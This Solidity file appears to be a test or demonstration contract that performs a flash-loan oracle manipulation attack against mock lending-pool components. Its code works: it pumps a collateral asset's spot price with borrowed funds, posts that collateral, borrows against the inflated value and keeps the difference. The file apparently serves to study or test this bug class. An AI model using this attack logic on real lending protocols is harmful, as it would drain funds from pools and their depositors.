// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

import { MockERC20 } from "../../src/mocks/MockERC20.sol";
import { MockPair } from "../../src/mocks/MockPair.sol";
import { MockFlashLoanProvider } from "../../src/mocks/MockFlashLoanProvider.sol";
import { IFlashLoanReceiver } from "../../src/mocks/IFlashLoanReceiver.sol";

interface ILendingPool {
    function depositCollateral(uint256 amount) external;
    function borrow(uint256 amount) external;
}

/// @notice One transaction, entirely self-funded by the flash loan: borrow
/// the pool's own borrowable asset, swap it into the collateral asset
/// (which pumps the collateral's spot price), deposit everything just
/// bought as collateral, and borrow against it at the inflated price.
/// @dev No pre-existing capital is needed - that is what makes this bug
/// class dangerous: an attacker does not need to already hold collateral,
/// only to be able to take a flash loan.
contract OracleAttacker is IFlashLoanReceiver {
    MockFlashLoanProvider public immutable lender;
    MockPair public immutable pair;
    ILendingPool public immutable pool;
    MockERC20 public immutable collateralToken;
    MockERC20 public immutable borrowToken;

    uint256 public collateralPosted;
    uint256 public profit;

    error OnlyLender();
    error Unprofitable(uint256 have, uint256 need);

    constructor(
        MockFlashLoanProvider _lender,
        MockPair _pair,
        ILendingPool _pool,
        MockERC20 _collateralToken,
        MockERC20 _borrowToken
    ) {
        lender = _lender;
        pair = _pair;
        pool = _pool;
        collateralToken = _collateralToken;
        borrowToken = _borrowToken;

        _borrowToken.approve(address(_pair), type(uint256).max);
        _borrowToken.approve(address(_lender), type(uint256).max);
        _collateralToken.approve(address(_pool), type(uint256).max);
    }

    /// @param flashAmount how much borrowToken to flash-borrow and spend
    /// buying the collateral asset, pushing its spot price up.
    /// @param borrowAmount how much borrowToken to borrow from the pool
    /// once the freshly bought collateral is posted at the inflated price.
    function launch(uint256 flashAmount, uint256 borrowAmount) external {
        lender.flashLoan(flashAmount, abi.encode(borrowAmount));
    }

    function onFlashLoan(address token, uint256 amount, uint256 fee, bytes calldata data)
        external
        override
    {
        if (msg.sender != address(lender)) revert OnlyLender();
        uint256 borrowAmount = abi.decode(data, (uint256));

        // Step 1: buy the collateral asset with the entire flash loan,
        // pumping its spot price in the same transaction.
        collateralPosted = pair.swap(token, amount, address(this));

        // Step 2: post everything just bought as collateral - the pool
        // values it at the price step 1 just produced.
        pool.depositCollateral(collateralPosted);

        // Step 3: borrow against that inflated valuation.
        pool.borrow(borrowAmount);

        uint256 have = borrowToken.balanceOf(address(this));
        uint256 need = amount + fee;
        if (have < need) revert Unprofitable(have, need);

        borrowToken.transfer(address(lender), need);
        profit = have - need;
    }
}
